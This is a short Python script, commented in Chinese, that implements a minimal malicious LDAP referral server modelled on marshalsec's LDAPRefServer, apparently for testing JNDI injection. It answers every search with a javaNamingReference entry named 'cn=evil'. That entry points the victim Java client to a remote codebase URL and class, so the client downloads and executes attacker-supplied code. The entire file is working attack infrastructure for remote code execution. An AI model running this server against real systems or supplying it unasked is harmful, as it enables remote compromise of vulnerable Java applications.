#!/usr/bin/env python3
"""最小 LDAP referral 服务器（验证用，等价 marshalsec.jndi.LDAPRefServer）
用法: python3 ldap_ref_server.py <本地IP> <端口> <codebase URL> <类名>
"""
import socket
import sys
import threading


def ber_len(n):
    if n < 0x80:
        return bytes([n])
    out = b""
    while n:
        out = bytes([n & 0xFF]) + out
        n >>= 8
    return bytes([0x80 | len(out)]) + out


def ber(tag, payload):
    return bytes([tag]) + ber_len(len(payload)) + payload


def attribute(name, value):
    # Attribute = SEQUENCE { type LDAPString, values SET OF LDAPString }
    return ber(0x30, ber(0x04, name.encode()) + ber(0x31, ber(0x04, value.encode())))


def handle(conn, addr, codebase, cls):
    try:
        while True:
            hdr = conn.recv(2)
            if len(hdr) < 2:
                return
            length = hdr[1]
            if length & 0x80:
                nbytes = length & 0x7F
                length = int.from_bytes(conn.recv(nbytes), "big")
            data = b""
            while len(data) < length:
                chunk = conn.recv(length - len(data))
                if not chunk:
                    return
                data += chunk

            # 解析 messageID: INTEGER
            if data[0] != 0x02:
                return
            mid_len = data[1]
            mid_total = 2 + mid_len
            mid = data[:mid_total]

            op = data[mid_total]
            if op == 0x60:  # bindRequest -> bindResponse (success)
                resp = ber(0x30, mid + ber(0x61, ber(0x0A, b"\x00") + b"\x04\x00" + b"\x04\x00"))
                conn.sendall(resp)
                print(f"[{addr}] bind ok")
            elif op == 0x63:  # searchRequest -> entry + done
                attrs = (
                    attribute("objectClass", "javaNamingReference")
                    + attribute("javaClassName", cls)
                    + attribute("javaFactory", cls)
                    + attribute("javaCodeBase", codebase)
                )
                entry = ber(0x04, b"cn=evil") + ber(0x30, attrs)
                done = ber(0x65, ber(0x0A, b"\x00") + b"\x04\x00" + b"\x04\x00")
                conn.sendall(ber(0x30, mid + ber(0x64, entry) + done))
                print(f"[{addr}] referral sent -> {codebase}{cls}.class")
            else:
                print(f"[{addr}] unhandled op {op:#x}")
                return
    except Exception as e:
        print(f"[{addr}] conn err: {e}")


def main():
    ip, port, codebase, cls = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((ip, port))
    srv.listen(5)
    print(f"[ldap-ref] listening {ip}:{port} -> {codebase}{cls}.class")
    while True:
        c, a = srv.accept()
        threading.Thread(target=handle, args=(c, a, codebase, cls), daemon=True).start()


if __name__ == "__main__":
    main()
